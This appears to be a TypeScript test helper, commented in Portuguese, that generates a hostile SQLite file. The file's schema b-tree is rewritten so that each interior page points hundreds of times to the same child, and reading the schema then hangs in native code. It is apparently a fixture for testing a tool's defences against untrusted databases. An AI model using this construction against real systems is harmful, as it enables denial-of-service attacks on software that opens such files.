// Um SQLite feito para travar quem lê o esquema (revisão final do Fable, I2; prova 3, `hostil/bomba.cjs`): o b-tree do
// `sqlite_master` vira um DAG, com cada página interior apontando `k` vezes para a mesma filha, em `niveis` níveis. Ler
// o esquema percorre a folha `k^niveis` vezes, dentro de uma chamada nativa do SQLite, que `Worker.terminate()` não
// interrompe. Com 240 ponteiros em 3 níveis a leitura leva uns 14 s; com 680 em 6 níveis não termina. Arquivo de 20 a
// 32 KiB, gerado no teste numa pasta temporária (nada de binário no repositório).
import { readFileSync, rmSync, writeFileSync } from 'node:fs';
import { DatabaseSync } from 'node:sqlite';

const P = 4096;

/** Grava em `saida` o banco hostil e devolve o tamanho em bytes. */
export function montarBancoHostil(saida: string, k = 680, niveis = 6): number {
  const base = `${saida}.base`;
  rmSync(base, { force: true });
  const db = new DatabaseSync(base);
  try {
    db.exec('PRAGMA page_size=4096; PRAGMA journal_mode=DELETE; CREATE TABLE t(a); PRAGMA user_version=2;');
  } finally {
    db.close();
  }
  const orig = readFileSync(base);
  rmSync(base, { force: true });
  const p1 = orig.subarray(0, P);
  // a folha original do sqlite_master (página 1, cabeçalho do b-tree em 100)
  if (p1[100] !== 0x0d) throw new Error('a página 1 não é folha');
  const nCell = p1.readUInt16BE(103);
  const conteudo = p1.readUInt16BE(105);
  const ponteiros: number[] = [];
  for (let i = 0; i < nCell; i++) ponteiros.push(p1.readUInt16BE(108 + 2 * i));
  // páginas: 1 (raiz) a `niveis`, interiores; `niveis + 1`, a folha com as linhas; `niveis + 2`, a raiz da tabela t
  const total = niveis + 2;
  const out = Buffer.alloc(total * P);
  orig.copy(out, 0, 0, 100); // cabeçalho do arquivo
  out.writeUInt32BE(total, 28); // tamanho em páginas
  const interior = (pagina: number, filha: number) => {
    const ini = (pagina - 1) * P;
    const h = pagina === 1 ? 100 : 0;
    const cel = P - 8; // uma célula só: 4 bytes da filha e a chave (varint 1)
    out.writeUInt32BE(filha, ini + cel);
    out[ini + cel + 4] = 1;
    out[ini + h] = 0x05;
    out.writeUInt16BE(0, ini + h + 1);
    out.writeUInt16BE(k, ini + h + 3);
    out.writeUInt16BE(cel, ini + h + 5);
    out[ini + h + 7] = 0;
    out.writeUInt32BE(filha, ini + h + 8); // ponteiro da direita
    for (let i = 0; i < k; i++) out.writeUInt16BE(cel, ini + h + 12 + 2 * i);
  };
  for (let p = 1; p <= niveis; p++) interior(p, p + 1);
  const f = niveis * P;
  p1.copy(out, f + conteudo, conteudo, P);
  out[f] = 0x0d;
  out.writeUInt16BE(0, f + 1);
  out.writeUInt16BE(nCell, f + 3);
  out.writeUInt16BE(conteudo, f + 5);
  out[f + 7] = 0;
  ponteiros.forEach((x, i) => out.writeUInt16BE(x, f + 8 + 2 * i));
  orig.copy(out, (total - 1) * P, P, 2 * P);
  writeFileSync(saida, out);
  return out.length;
}
